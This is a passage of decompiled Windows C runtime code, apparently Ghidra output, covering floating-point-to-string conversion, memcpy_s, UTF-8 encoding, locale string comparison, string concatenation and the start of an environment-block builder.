          uVar24 = uVar25 - 0x432 & 0x1f;
          uVar18 = uVar25 - 0x432 >> 5;
          sVar3 = (sbyte)uVar24;
          bVar10 = 0x20 - sVar3;
          uVar25 = (int)(1L << (bVar10 & 0x3f)) - 1;
          puVar1 = (uint *)((longlong)&local_794 + (ulonglong)uVar23 * 4);
          iVar12 = 0x1f;
          bVar27 = *puVar1 == 0;
          if (!bVar27) {
            for (; *puVar1 >> iVar12 == 0; iVar12 = iVar12 + -1) {
            }
          }
          if (bVar27) {
            iVar12 = 0;
          }
          else {
            iVar12 = iVar12 + 1;
          }
          if ((uVar16 + uVar18 < 0x74) &&
             (local_798 = (0x20U - iVar12 < uVar24) + uVar16 + uVar18, local_798 < 0x74)) {
            uVar23 = local_798;
            while (uVar23 = uVar23 - 1, uVar23 != uVar18 - 1) {
              uVar24 = uVar23 - uVar18;
              if (uVar24 < uVar16) {
                uVar13 = *(uint *)((longlong)&local_794 + (ulonglong)uVar24 * 4);
              }
              else {
                uVar13 = 0;
              }
              if (uVar24 - 1 < uVar16) {
                uVar24 = *(uint *)((longlong)&local_794 + (ulonglong)(uVar24 - 1) * 4);
              }
              else {
                uVar24 = 0;
              }
              *(uint *)((longlong)&local_794 + (ulonglong)uVar23 * 4) =
                   (uVar24 & ~uVar25) >> (bVar10 & 0x1f) | (uVar13 & uVar25) << sVar3;
            }
            uVar6 = 0;
            if (uVar18 != 0) {
              do {
                *(undefined4 *)((longlong)&local_794 + uVar6 * 4) = 0;
                uVar23 = (int)uVar6 + 1;
                uVar6 = (ulonglong)uVar23;
              } while (uVar23 != uVar18);
            }
          }
          else {
            local_3f8 = 0;
            local_798 = 0;
            memcpy_s(&local_794,0x1cc,local_3f4,0);
          }
          local_3f4[0] = 4;
        }
        local_3f4[1] = 0;
        _MaxCount = 4;
        local_3f8 = 1;
        uVar23 = local_798;
      }
      uVar26 = 1;
      local_5c8 = local_3f8;
      memcpy_s(local_5c4,0x1cc,local_3f4,_MaxCount);
      if ((int)uVar5 < 0) {
        uVar16 = -uVar5;
        local_7e8 = (uint *)CONCAT44(local_7e8._4_4_,uVar16);
        uVar6 = (ulonglong)uVar16 / 10;
        local_7f0 = (uint)uVar6;
        if (local_7f0 != 0) {
          do {
            local_7e0 = (uint)uVar6;
            if (0x26 < local_7e0) {
              local_7e0 = 0x26;
            }
            uVar16 = local_7e0 - 1;
            bVar10 = (&DAT_140025ba2)[(ulonglong)uVar16 * 4];
            bVar2 = (&DAT_140025ba3)[(ulonglong)uVar16 * 4];
            local_3f8 = (uint)bVar2 + (uint)bVar10;
            FUN_14001d600((undefined1 (*) [32])local_3f4,0,(ulonglong)bVar10 * 4);
            FUN_14001d9c0((undefined8 *)(local_3f4 + bVar10),
                          (undefined8 *)
                          (&DAT_140025290 +
                          (ulonglong)*(ushort *)(&DAT_140025ba0 + (ulonglong)uVar16 * 4) * 4),
                          (ulonglong)bVar2 << 2);
            if (local_3f8 < 2) {
              uVar6 = (ulonglong)local_3f4[0];
              if (local_3f4[0] == 0) {
LAB_140018db1:
                local_798 = 0;
                uVar23 = local_798;
                goto LAB_140019077;
              }
              if ((local_3f4[0] == 1) || (uVar23 == 0)) goto LAB_140019077;
              uVar22 = 0;
              uVar15 = 0;
              do {
                uVar14 = *(uint *)((longlong)&local_794 + uVar15 * 4) * uVar6 + uVar22;
                *(int *)((longlong)&local_794 + uVar15 * 4) = (int)uVar14;
                uVar22 = uVar14 >> 0x20;
                iVar12 = (int)(uVar14 >> 0x20);
                uVar16 = (int)uVar15 + 1;
                uVar15 = (ulonglong)uVar16;
              } while (uVar16 != uVar23);
LAB_140018dfb:
              uVar23 = local_798;
              if (iVar12 == 0) goto LAB_140019077;
              if (local_798 < 0x73) {
                *(int *)((longlong)&local_794 + (ulonglong)local_798 * 4) = iVar12;
                local_798 = local_798 + 1;
                uVar23 = local_798;
                goto LAB_140019077;
              }
              uVar23 = 0;
              local_798 = 0;
              bVar27 = false;
            }
            else {
              if (uVar23 < 2) {
                uVar16 = (uint)local_794;
                uVar6 = local_794 & 0xffffffff;
                uVar22 = (ulonglong)local_3f8 << 2;
                local_798 = local_3f8;
                if ((ulonglong)local_3f8 != 0) {
                  if (uVar22 < 0x1cd) {
                    FUN_14001d9c0(&local_794,(undefined8 *)local_3f4,uVar22);
                  }
                  else {
                    FUN_14001d600((undefined1 (*) [32])&local_794,0,0x1cc);
                    p_Var8 = FUN_14000f0a0();
                    *(undefined4 *)p_Var8 = 0x22;
                    FUN_14000eef8();
                  }
                }
                if (uVar16 == 0) goto LAB_140018db1;
                uVar23 = local_798;
                if ((uVar16 != 1) && (local_798 != 0)) {
                  uVar22 = 0;
                  uVar15 = 0;
                  do {
                    uVar14 = *(uint *)((longlong)&local_794 + uVar15 * 4) * uVar6 + uVar22;
                    *(int *)((longlong)&local_794 + uVar15 * 4) = (int)uVar14;
                    uVar22 = uVar14 >> 0x20;
                    iVar12 = (int)(uVar14 >> 0x20);
                    uVar23 = (int)uVar15 + 1;
                    uVar15 = (ulonglong)uVar23;
                  } while (uVar23 != local_798);
                  goto LAB_140018dfb;
                }
              }
              else {
                local_7b0 = (uint *)&local_794;
                local_7c8 = local_3f4;
                uVar16 = local_3f8;
                if (local_3f8 < uVar23) {
                  uVar16 = uVar23;
                  local_7c8 = (uint *)&local_794;
                  local_7b0 = local_3f4;
                  uVar23 = local_3f8;
                }
                uVar22 = 0;
                uVar6 = 0;
                local_228 = 0;
                if (uVar23 != 0) {
                  do {
                    uVar18 = local_7b0[uVar6];
                    iVar12 = (int)uVar6;
                    if (uVar18 == 0) {
                      if (iVar12 == (int)uVar22) {
                        local_224[uVar6] = 0;
                        uVar22 = (ulonglong)(iVar12 + 1U);
                        local_228 = iVar12 + 1U;
                      }
                    }
                    else {
                      uVar15 = 0;
                      if (uVar16 != 0) {
                        do {
                          iVar20 = (int)uVar6;
                          uVar14 = uVar6;
                          if (iVar20 == 0x73) break;
                          if (iVar20 == (int)uVar22) {
                            local_224[uVar6] = 0;
                            local_228 = iVar20 + 1;
                          }
                          uVar14 = (ulonglong)(iVar20 + 1U);
                          uVar15 = (ulonglong)local_7c8[(uint)(iVar20 + -iVar12)] *
                                   (ulonglong)uVar18 + uVar15 + (ulonglong)local_224[uVar6];
                          local_224[uVar6] = (uint)uVar15;
                          uVar22 = (ulonglong)local_228;
                          uVar15 = uVar15 >> 0x20;
                          uVar6 = uVar14;
                        } while (iVar20 + 1U + -iVar12 != uVar16);
                        uVar18 = (uint)uVar15;
                        uVar6 = uVar14;
                        while (uVar18 != 0) {
                          iVar20 = (int)uVar6;
                          if (iVar20 == 0x73) goto LAB_14001911e;
                          if (iVar20 == (int)uVar22) {
                            local_224[uVar6] = 0;
                            local_228 = iVar20 + 1;
                          }
                          uVar18 = local_224[uVar6];
                          local_224[uVar6] = (uint)(uVar18 + uVar15);
                          uVar22 = (ulonglong)local_228;
                          uVar18 = (uint)(uVar18 + uVar15 >> 0x20);
                          uVar15 = (ulonglong)uVar18;
                          uVar6 = (ulonglong)(iVar20 + 1);
                        }
                      }
                      if ((int)uVar6 == 0x73) goto LAB_14001911e;
                    }
                    uVar6 = (ulonglong)(iVar12 + 1U);
                  } while (iVar12 + 1U != uVar23);
                }
                local_798 = (uint)uVar22;
                uVar23 = 0;
                if (uVar22 != 0) {
                  if (uVar22 << 2 < 0x1cd) {
                    FUN_14001d9c0(&local_794,(undefined8 *)local_224,uVar22 << 2);
                    uVar23 = local_798;
                  }
                  else {
                    FUN_14001d600((undefined1 (*) [32])&local_794,0,0x1cc);
                    p_Var8 = FUN_14000f0a0();
                    *(undefined4 *)p_Var8 = 0x22;
                    FUN_14000eef8();
                    uVar23 = local_798;
                  }
                }
              }
LAB_140019077:
              bVar27 = true;
            }
            if (!bVar27) goto LAB_14001911e;
            local_7f0 = local_7f0 - local_7e0;
            uVar6 = (ulonglong)local_7f0;
          } while (local_7f0 != 0);
          uVar16 = (uint)local_7e8;
        }
        uVar18 = local_5c8;
        if (uVar16 % 10 != 0) {
          uVar16 = *(uint *)(&DAT_140025c38 + (ulonglong)(uVar16 % 10 - 1) * 4);
          if (uVar16 == 0) {
LAB_14001911e:
            local_798 = 0;
            uVar18 = local_5c8;
            uVar23 = local_798;
          }
          else if ((uVar16 != 1) && (uVar23 != 0)) {
            uVar6 = 0;
            uVar22 = 0;
            do {
              uVar15 = (ulonglong)*(uint *)((longlong)&local_794 + uVar22 * 4) * (ulonglong)uVar16 +
                       uVar6;
              *(int *)((longlong)&local_794 + uVar22 * 4) = (int)uVar15;
              uVar6 = uVar15 >> 0x20;
              uVar18 = (int)uVar22 + 1;
              uVar22 = (ulonglong)uVar18;
            } while (uVar18 != uVar23);
            iVar12 = (int)(uVar15 >> 0x20);
            uVar18 = local_5c8;
            uVar23 = local_798;
            if (iVar12 != 0) {
              if (0x72 < local_798) goto LAB_14001911e;
              *(int *)((longlong)&local_794 + (ulonglong)local_798 * 4) = iVar12;
              local_798 = local_798 + 1;
              uVar23 = local_798;
            }
          }
        }
      }
      else {
        uVar6 = (ulonglong)uVar5 / 10;
        uVar16 = (uint)uVar6;
        uVar18 = local_5c8;
        while (uVar16 != 0) {
          local_7e0 = (uint)uVar6;
          if (0x26 < local_7e0) {
            local_7e0 = 0x26;
          }
          uVar25 = local_7e0 - 1;
          bVar10 = (&DAT_140025ba2)[(ulonglong)uVar25 * 4];
          bVar2 = (&DAT_140025ba3)[(ulonglong)uVar25 * 4];
          local_3f8 = (uint)bVar2 + (uint)bVar10;
          FUN_14001d600((undefined1 (*) [32])local_3f4,0,(ulonglong)bVar10 * 4);
          FUN_14001d9c0((undefined8 *)(local_3f4 + bVar10),
                        (undefined8 *)
                        (&DAT_140025290 +
                        (ulonglong)*(ushort *)(&DAT_140025ba0 + (ulonglong)uVar25 * 4) * 4),
                        (ulonglong)bVar2 << 2);
          uVar25 = local_5c4[0];
          if (local_3f8 < 2) {
            uVar6 = (ulonglong)local_3f4[0];
            if (local_3f4[0] == 0) {
LAB_1400188d1:
              local_5c8 = 0;
LAB_1400188d4:
              uVar18 = local_5c8;
              goto LAB_140018c2c;
            }
            if ((local_3f4[0] == 1) || (uVar18 == 0)) goto LAB_140018c2c;
            uVar22 = 0;
            uVar15 = 0;
            do {
              uVar14 = local_5c4[uVar15] * uVar6 + uVar22;
              local_5c4[uVar15] = (uint)uVar14;
              uVar22 = uVar14 >> 0x20;
              uVar25 = (uint)(uVar14 >> 0x20);
              uVar24 = (int)uVar15 + 1;
              uVar15 = (ulonglong)uVar24;
            } while (uVar24 != uVar18);
LAB_140018973:
            uVar18 = local_5c8;
            if (uVar25 == 0) goto LAB_140018c2c;
            if (local_5c8 < 0x73) {
              local_5c4[local_5c8] = uVar25;
              local_5c8 = local_5c8 + 1;
              goto LAB_1400188d4;
            }
            uVar18 = 0;
            local_5c8 = 0;
            bVar27 = false;
          }
          else {
            if (uVar18 < 2) {
              uVar6 = (ulonglong)local_5c4[0];
              uVar22 = (ulonglong)local_3f8 << 2;
              local_5c8 = local_3f8;
              if ((ulonglong)local_3f8 != 0) {
                if (uVar22 < 0x1cd) {
                  FUN_14001d9c0((undefined8 *)local_5c4,(undefined8 *)local_3f4,uVar22);
                }
                else {
                  FUN_14001d600((undefined1 (*) [32])local_5c4,0,0x1cc);
                  p_Var8 = FUN_14000f0a0();
                  *(undefined4 *)p_Var8 = 0x22;
                  FUN_14000eef8();
                }
              }
              if (uVar25 == 0) goto LAB_1400188d1;
              uVar18 = local_5c8;
              if ((uVar25 != 1) && (local_5c8 != 0)) {
                uVar22 = 0;
                uVar15 = 0;
                do {
                  uVar14 = local_5c4[uVar15] * uVar6 + uVar22;
                  local_5c4[uVar15] = (uint)uVar14;
                  uVar22 = uVar14 >> 0x20;
                  uVar25 = (uint)(uVar14 >> 0x20);
                  uVar18 = (int)uVar15 + 1;
                  uVar15 = (ulonglong)uVar18;
                } while (uVar18 != local_5c8);
                goto LAB_140018973;
              }
            }
            else {
              local_7c8 = local_5c4;
              local_7e8 = local_3f4;
              uVar25 = local_3f8;
              if (local_3f8 < uVar18) {
                uVar25 = uVar18;
                local_7e8 = local_5c4;
                uVar18 = local_3f8;
                local_7c8 = local_3f4;
              }
              local_5c8 = 0;
              uVar6 = 0;
              local_228 = 0;
              if (uVar18 != 0) {
                do {
                  uVar24 = local_7c8[uVar6];
                  uVar13 = (uint)uVar6;
                  if (uVar24 == 0) {
                    if (uVar13 == local_5c8) {
                      local_224[uVar6] = 0;
                      local_5c8 = uVar13 + 1;
                      local_228 = local_5c8;
                    }
                  }
                  else {
                    uVar22 = 0;
                    if (uVar25 != 0) {
                      do {
                        uVar19 = (uint)uVar6;
                        uVar15 = uVar6;
                        if (uVar19 == 0x73) break;
                        if (uVar19 == local_5c8) {
                          local_224[uVar6] = 0;
                          local_228 = uVar19 + 1;
                        }
                        uVar15 = (ulonglong)(uVar19 + 1);
                        uVar22 = (ulonglong)local_7e8[uVar19 + -uVar13] * (ulonglong)uVar24 +
                                 (ulonglong)local_224[uVar6] + uVar22;
                        local_224[uVar6] = (uint)uVar22;
                        uVar22 = uVar22 >> 0x20;
                        uVar6 = uVar15;
                        local_5c8 = local_228;
                      } while (uVar19 + 1 + -uVar13 != uVar25);
                      uVar24 = (uint)uVar22;
                      uVar6 = uVar15;
                      while (uVar24 != 0) {
                        uVar19 = (uint)uVar6;
                        if (uVar19 == 0x73) goto LAB_140018cf6;
                        if (uVar19 == local_5c8) {
                          local_224[uVar6] = 0;
                          local_228 = uVar19 + 1;
                        }
                        uVar24 = local_224[uVar6];
                        local_224[uVar6] = (uint)(uVar24 + uVar22);
                        uVar24 = (uint)(uVar24 + uVar22 >> 0x20);
                        uVar22 = (ulonglong)uVar24;
                        uVar6 = (ulonglong)(uVar19 + 1);
                        local_5c8 = local_228;
                      }
                    }
                    if ((int)uVar6 == 0x73) goto LAB_140018cf6;
                  }
                  uVar6 = (ulonglong)(uVar13 + 1);
                } while (uVar13 + 1 != uVar18);
              }
              uVar6 = (ulonglong)local_5c8 << 2;
              uVar18 = local_5c8;
              if ((ulonglong)local_5c8 != 0) {
                if (uVar6 < 0x1cd) {
                  FUN_14001d9c0((undefined8 *)local_5c4,(undefined8 *)local_224,uVar6);
                  uVar18 = local_5c8;
                }
                else {
                  FUN_14001d600((undefined1 (*) [32])local_5c4,0,0x1cc);
                  p_Var8 = FUN_14000f0a0();
                  *(undefined4 *)p_Var8 = 0x22;
                  FUN_14000eef8();
                  uVar18 = local_5c8;
                }
              }
            }
LAB_140018c2c:
            bVar27 = true;
          }
          if (!bVar27) goto LAB_140018cf6;
          uVar16 = uVar16 - local_7e0;
          uVar6 = (ulonglong)uVar16;
        }
        if (uVar5 % 10 != 0) {
          uVar16 = *(uint *)(&DAT_140025c38 + (ulonglong)(uVar5 % 10 - 1) * 4);
          if (uVar16 == 0) {
LAB_140018cf6:
            local_5c8 = 0;
LAB_140018cf9:
            uVar18 = local_5c8;
          }
          else if ((uVar16 != 1) && (uVar18 != 0)) {
            uVar6 = 0;
            uVar22 = 0;
            do {
              uVar15 = (ulonglong)local_5c4[uVar22] * (ulonglong)uVar16 + uVar6;
              local_5c4[uVar22] = (uint)uVar15;
              uVar6 = uVar15 >> 0x20;
              uVar25 = (int)uVar22 + 1;
              uVar22 = (ulonglong)uVar25;
            } while (uVar25 != uVar18);
            uVar16 = (uint)(uVar15 >> 0x20);
            uVar18 = local_5c8;
            if (uVar16 != 0) {
              if (0x72 < local_5c8) goto LAB_140018cf6;
              local_5c4[local_5c8] = uVar16;
              local_5c8 = local_5c8 + 1;
              goto LAB_140018cf9;
            }
          }
        }
      }
      pcVar21 = local_7a8;
      if (uVar23 != 0) {
        uVar6 = 0;
        uVar22 = 0;
        do {
          uVar15 = uVar6 + (ulonglong)*(uint *)((longlong)&local_794 + uVar22 * 4) * 10;
          *(int *)((longlong)&local_794 + uVar22 * 4) = (int)uVar15;
          uVar16 = (int)uVar22 + 1;
          uVar22 = (ulonglong)uVar16;
          uVar6 = uVar15 >> 0x20;
        } while (uVar16 != uVar23);
        iVar12 = (int)(uVar15 >> 0x20);
        if (iVar12 != 0) {
          if (local_798 < 0x73) {
            *(int *)((longlong)&local_794 + (ulonglong)local_798 * 4) = iVar12;
            local_798 = local_798 + 1;
          }
          else {
            local_798 = 0;
          }
        }
      }
      uVar6 = FUN_140017ca0(&local_798,&local_5c8);
      if ((int)uVar6 == 10) {
        uVar5 = uVar5 + 1;
        *pcVar21 = '1';
        pcVar17 = pcVar21 + 1;
        if (uVar18 != 0) {
          uVar6 = 0;
          uVar22 = 0;
          do {
            uVar15 = uVar6 + (ulonglong)local_5c4[uVar22] * 10;
            local_5c4[uVar22] = (uint)uVar15;
            uVar23 = (int)uVar22 + 1;
            uVar22 = (ulonglong)uVar23;
            uVar6 = uVar15 >> 0x20;
          } while (uVar23 != uVar18);
          uVar23 = (uint)(uVar15 >> 0x20);
          if (uVar23 != 0) {
            if (local_5c8 < 0x73) {
              local_5c4[local_5c8] = uVar23;
              local_5c8 = local_5c8 + 1;
            }
            else {
              local_5c8 = 0;
            }
          }
        }
      }
      else if ((int)uVar6 == 0) {
        uVar5 = uVar5 - 1;
        pcVar17 = pcVar21;
      }
      else {
        pcVar17 = pcVar21 + 1;
        *pcVar21 = (char)uVar6 + '0';
      }
      local_7a0[1] = uVar5;
      uVar23 = local_7ec;
      if (((-1 < (int)uVar5) && (local_7ec < 0x80000000)) && (local_7dc == 0)) {
        uVar23 = local_7ec + uVar5;
      }
      uVar6 = (ulonglong)uVar23;
      if (param_6 - 1U < (ulonglong)uVar23) {
        uVar6 = param_6 - 1U;
      }
      pcVar21 = pcVar21 + uVar6;
      bVar27 = false;
      while ((pcVar17 != pcVar21 && (local_798 != 0))) {
        uVar6 = 0;
        uVar22 = 0;
        do {
          uVar15 = (ulonglong)*(uint *)((longlong)&local_794 + uVar22 * 4) * 1000000000 + uVar6;
          *(int *)((longlong)&local_794 + uVar22 * 4) = (int)uVar15;
          uVar6 = uVar15 >> 0x20;
          uVar23 = (int)uVar22 + 1;
          uVar22 = (ulonglong)uVar23;
        } while (uVar23 != local_798);
        iVar12 = (int)(uVar15 >> 0x20);
        if (iVar12 != 0) {
          if (local_798 < 0x73) {
            *(int *)((longlong)&local_794 + (ulonglong)local_798 * 4) = iVar12;
            local_798 = local_798 + 1;
          }
          else {
            local_798 = 0;
          }
        }
        uVar6 = FUN_140017ca0(&local_798,&local_5c8);
        uVar23 = 8;
        do {
          uVar22 = (uVar6 & 0xffffffff) / 10;
          cVar11 = (char)uVar6 + (char)uVar22 * -10 + '0';
          if (uVar23 < (uint)((int)pcVar21 - (int)pcVar17)) {
            pcVar17[uVar23] = cVar11;
          }
          else if (cVar11 != '0') {
            bVar27 = true;
          }
          uVar23 = uVar23 - 1;
          uVar6 = uVar22;
        } while (uVar23 != 0xffffffff);
        lVar9 = (longlong)pcVar21 - (longlong)pcVar17;
        if (9 < lVar9) {
          lVar9 = 9;
        }
        pcVar17 = pcVar17 + lVar9;
      }
      *pcVar17 = '\0';
      if ((local_798 != 0) || (bVar27)) {
        uVar26 = 0;
      }
      local_7dc = 0;
      FUN_14001b500(&local_7dc,local_7d0,local_7cc);
      goto LAB_140019358;
    }
    param_4[1] = 0;
    pcVar21 = "0";
  }
  else {
    if (uVar6 != 0x7ff) goto LAB_1400182ce;
    if ((param_1 & 0xfffffffffffff) == 0) {
      uVar23 = 1;
    }
    else if (((longlong)param_1 < 0) && ((param_1 & 0xfffffffffffff) == 0x8000000000000)) {
      uVar23 = 4;
    }
    else {
      uVar23 = ~(uint)(param_1 >> 0x33) & 1 | 2;
    }
    param_4[1] = 1;
    if (uVar23 == 1) {
      uVar26 = FUN_14000eab0(param_5,param_6,0x140025c60);
      if ((int)uVar26 != 0) goto LAB_140019395;
      uVar26 = 0;
      goto LAB_140019358;
    }
    if (uVar23 == 2) {
      pcVar21 = "1#QNAN";
    }
    else if (uVar23 == 3) {
      pcVar21 = "1#SNAN";
    }
    else {
      if (uVar23 != 4) goto LAB_1400182ce;
      pcVar21 = "1#IND";
    }
  }
  uVar7 = FUN_14000eab0(param_5,param_6,(longlong)pcVar21);
  if ((int)uVar7 != 0) {
LAB_140019395:
                    /* WARNING: Subroutine does not return */
    _invoke_watson((wchar_t *)0x0,(wchar_t *)0x0,(wchar_t *)0x0,0,0);
  }
LAB_140019358:
  if (local_7b8 != '\0') {
    FUN_14001b590((uint *)local_7c0);
  }
  return uVar26;
}


// Function: memcpy_s

/* Library Function - Single Match
    memcpy_s
   
   Libraries: Visual Studio 2015, Visual Studio 2017, Visual Studio 2019 */

errno_t __cdecl memcpy_s(void *_Dst,rsize_t _DstSize,void *_Src,rsize_t _MaxCount)

{
  __acrt_ptd *p_Var1;
  errno_t eVar2;
  
  if (_MaxCount == 0) {
LAB_1400193c9:
    eVar2 = 0;
  }
  else {
    if (_Dst == (void *)0x0) {
LAB_1400193d2:
      p_Var1 = FUN_14000f0a0();
      eVar2 = 0x16;
    }
    else {
      if ((_Src != (void *)0x0) && (_MaxCount <= _DstSize)) {
        FUN_14001d9c0(_Dst,_Src,_MaxCount);
        goto LAB_1400193c9;
      }
      FUN_14001d600(_Dst,0,_DstSize);
      if (_Src == (void *)0x0) goto LAB_1400193d2;
      if (_MaxCount <= _DstSize) {
        return 0x16;
      }
      p_Var1 = FUN_14000f0a0();
      eVar2 = 0x22;
    }
    *(errno_t *)p_Var1 = eVar2;
    FUN_14000eef8();
  }
  return eVar2;
}


// Function: fegetround

/* Library Function - Single Match
    fegetround
   
   Library: Visual Studio 2019 Release */

void fegetround(void)

{
  uint uVar1;
  
  uVar1 = FUN_14001bcf0();
  FUN_14001bce0(uVar1);
  return;
}


// Function: FUN_140019454

undefined8 FUN_140019454(byte *param_1,uint param_2,undefined8 *param_3,longlong param_4)

{
  byte bVar1;
  undefined8 uVar2;
  byte bVar3;
  longlong lVar4;
  longlong lVar5;
  
  if (param_1 != (byte *)0x0) {
    if (param_2 != 0) {
      if ((param_2 & 0xffffff80) == 0) {
        *param_1 = (byte)param_2;
        return 1;
      }
      if ((param_2 & 0xfffff800) == 0) {
        lVar4 = 1;
        bVar3 = 0xc0;
        lVar5 = lVar4;
      }
      else if ((param_2 & 0xffff0000) == 0) {
        if (param_2 - 0xd800 < 0x800) {
LAB_1400194eb:
          uVar2 = FUN_140019500(param_3,param_4);
          return uVar2;
        }
        lVar4 = 2;
        bVar3 = 0xe0;
        lVar5 = lVar4;
      }
      else {
        if (((param_2 & 0xffe00000) != 0) || (0x10ffff < param_2)) goto LAB_1400194eb;
        lVar4 = 3;
        bVar3 = 0xf0;
        lVar5 = lVar4;
      }
      do {
        bVar1 = (byte)param_2;
        param_2 = param_2 >> 6;
        param_1[lVar4] = bVar1 & 0x3f | 0x80;
        lVar4 = lVar4 + -1;
      } while (lVar4 != 0);
      *param_1 = bVar3 | (byte)param_2;
      uVar2 = FUN_1400194f8(lVar5 + 1,param_3);
      return uVar2;
    }
    *param_1 = 0;
  }
  *param_3 = 0;
  return 1;
}


// Function: FUN_1400194f8

undefined8 FUN_1400194f8(undefined8 param_1,undefined8 *param_2)

{
  *param_2 = 0;
  return param_1;
}


// Function: FUN_140019500

undefined8 FUN_140019500(undefined8 *param_1,longlong param_2)

{
  *param_1 = 0;
  *(undefined1 *)(param_2 + 0x30) = 1;
  *(undefined4 *)(param_2 + 0x2c) = 0x2a;
  return 0xffffffffffffffff;
}


// Function: FUN_140019520

ulonglong FUN_140019520(byte *param_1,byte *param_2,ulonglong param_3)

{
  uint uVar1;
  int iVar2;
  ulonglong uVar3;
  longlong lVar4;
  __acrt_ptd *p_Var5;
  longlong local_20;
  longlong local_18;
  char local_10;
  
  if (DAT_14004c410 == 0) {
    uVar3 = FUN_14001c020(param_1,param_2,param_3);
  }
  else {
    local_10 = '\0';
    lVar4 = FUN_140010d6c();
    local_20 = *(longlong *)(lVar4 + 0x90);
    local_18 = *(longlong *)(lVar4 + 0x88);
    __acrt_update_locale_info(lVar4,&local_20);
    FUN_140010fec(lVar4,&local_18);
    if ((*(uint *)(lVar4 + 0x3a8) & 2) == 0) {
      *(uint *)(lVar4 + 0x3a8) = *(uint *)(lVar4 + 0x3a8) | 2;
      local_10 = '\x01';
    }
    if (param_3 == 0) {
      if (local_10 != '\0') {
        *(uint *)(lVar4 + 0x3a8) = *(uint *)(lVar4 + 0x3a8) & 0xfffffffd;
      }
      uVar3 = 0;
    }
    else if ((param_1 == (byte *)0x0) || (param_2 == (byte *)0x0)) {
      p_Var5 = FUN_14000f0a0();
      *(undefined4 *)p_Var5 = 0x16;
      FUN_14000eef8();
      if (local_10 != '\0') {
        *(uint *)(lVar4 + 0x3a8) = *(uint *)(lVar4 + 0x3a8) & 0xfffffffd;
      }
      uVar3 = 0x7fffffff;
    }
    else {
      uVar3 = 0x7fffffff;
      if (param_3 < 0x80000000) {
        if (*(ushort **)(local_20 + 0x130) == (ushort *)0x0) {
          uVar1 = FUN_14001c0b0(param_1,param_2,param_3,&local_20);
          if (local_10 != '\0') {
            *(uint *)(lVar4 + 0x3a8) = *(uint *)(lVar4 + 0x3a8) & 0xfffffffd;
          }
          return (ulonglong)uVar1;
        }
        iVar2 = __acrt_CompareStringA
                          ((__crt_locale_pointers *)&local_20,*(ushort **)(local_20 + 0x130),0x1001,
                           param_1,(int)param_3,param_2,(int)param_3,*(uint *)(local_20 + 0x14));
        if (iVar2 == 0) {
          p_Var5 = FUN_14000f0a0();
          *(undefined4 *)p_Var5 = 0x16;
        }
        else {
          uVar3 = (ulonglong)(iVar2 - 2);
        }
      }
      else {
        p_Var5 = FUN_14000f0a0();
        *(undefined4 *)p_Var5 = 0x16;
        FUN_14000eef8();
      }
      if (local_10 != '\0') {
        *(uint *)(lVar4 + 0x3a8) = *(uint *)(lVar4 + 0x3a8) & 0xfffffffd;
      }
    }
  }
  return uVar3;
}


// Function: FUN_1400196d0

undefined8 FUN_1400196d0(char *param_1,longlong param_2,longlong param_3)

{
  char cVar1;
  __acrt_ptd *p_Var2;
  char *pcVar3;
  longlong lVar4;
  
  if ((param_1 != (char *)0x0) && (param_2 != 0)) {
    pcVar3 = param_1;
    if (param_3 == 0) {
      *param_1 = '\0';
    }
    else {
      do {
        if (*pcVar3 == '\0') {
          lVar4 = param_3 - (longlong)pcVar3;
          do {
            cVar1 = pcVar3[lVar4];
            *pcVar3 = cVar1;
            pcVar3 = pcVar3 + 1;
            if (cVar1 == '\0') {
              return 0;
            }
            param_2 = param_2 + -1;
          } while (param_2 != 0);
          *param_1 = '\0';
          p_Var2 = FUN_14000f0a0();
          *(undefined4 *)p_Var2 = 0x22;
          FUN_14000eef8();
          return 0x22;
        }
        pcVar3 = pcVar3 + 1;
        param_2 = param_2 + -1;
      } while (param_2 != 0);
      *param_1 = '\0';
    }
  }
  p_Var2 = FUN_14000f0a0();
  *(undefined4 *)p_Var2 = 0x16;
  FUN_14000eef8();
  return 0x16;
}


// Function: FUN_14001975c

/* WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie */

undefined4 FUN_14001975c(longlong *param_1,undefined8 *param_2)

{
  bool bVar1;
  int iVar2;
  __acrt_ptd *p_Var3;
  longlong lVar4;
  char *pcVar5;
  byte *pbVar6;
  char *pcVar7;
  undefined8 uVar8;
  undefined4 uVar9;
  longlong *plVar10;
  longlong lVar11;
  ulonglong uVar12;
  ulonglong uVar13;
  char *pcVar14;
  ulonglong uVar15;
  longlong lVar16;
  longlong lVar17;
  undefined1 auStackY_a8 [32];
  LPVOID local_70;
  char *local_68;
  undefined8 *local_60;
  byte local_58 [16];
  ulonglong local_48;
  
  local_48 = DAT_14004b040 ^ (ulonglong)auStackY_a8;
  *param_2 = 0;
  if (param_1 == (longlong *)0x0) {
LAB_140019a0e:
    uVar9 = 0;
  }
  else {
    local_58[0] = 0x53;
    local_58[1] = 0x79;
    local_58[2] = 0x73;
    local_58[3] = 0x74;
    local_58[4] = 0x65;
    local_58[5] = 0x6d;
    local_58[6] = 0x52;
    local_58[7] = 0x6f;
    local_58[8] = 0x6f;
    local_58[9] = 0x74;
    bVar1 = false;
    local_58[10] = 0;
    local_70 = (LPVOID)0x0;
    local_60 = param_2;
    iVar2 = FUN_140012900(&local_70,(ulonglong *)0x0,local_58);
    if (iVar2 == 0) {
      if (local_70 == (LPVOID)0x0) {
        lVar17 = 0xb;
      }
      else {
        lVar16 = -1;
        do {
          lVar17 = lVar16;
          lVar16 = lVar17 + 1;
        } while (*(char *)((longlong)local_70 + lVar16) != '\0');
        lVar17 = lVar17 + 0xd;
      }
      lVar11 = 2;
      lVar16 = *param_1;
      plVar10 = param_1;
      while (lVar16 != 0) {
        lVar16 = *plVar10;
        lVar4 = -1;
        plVar10 = plVar10 + 1;
        do {
          lVar4 = lVar4 + 1;
        } while (*(char *)(lVar16 + lVar4) != '\0');
        lVar11 = lVar11 + 1 + lVar4;
        lVar16 = *plVar10;
      }
      pcVar5 = FUN_1400152dc();
      pcVar7 = pcVar5;
      if (pcVar5 == (char *)0x0) {
        FUN_14000f150((LPVOID)0x0);
        uVar9 = 0x16;
      }
      else {
        for (; pcVar14 = pcVar7, *pcVar7 != '='; pcVar7 = pcVar7 + lVar4 + 2) {
          lVar16 = -1;
          do {
            lVar4 = lVar16;
            lVar16 = lVar4 + 1;
          } while (pcVar7[lVar16] != '\0');
        }
        do {
          if (((pcVar14[1] == '\0') || (pcVar14[2] != ':')) || (pcVar14[3] != '=')) break;
          lVar16 = -1;
          do {
            lVar4 = lVar16;
            lVar16 = lVar4 + 1;
          } while (pcVar14[lVar4 + 5] != '\0');
          pcVar14 = pcVar14 + lVar4 + 6;
        } while (*pcVar14 == '=');
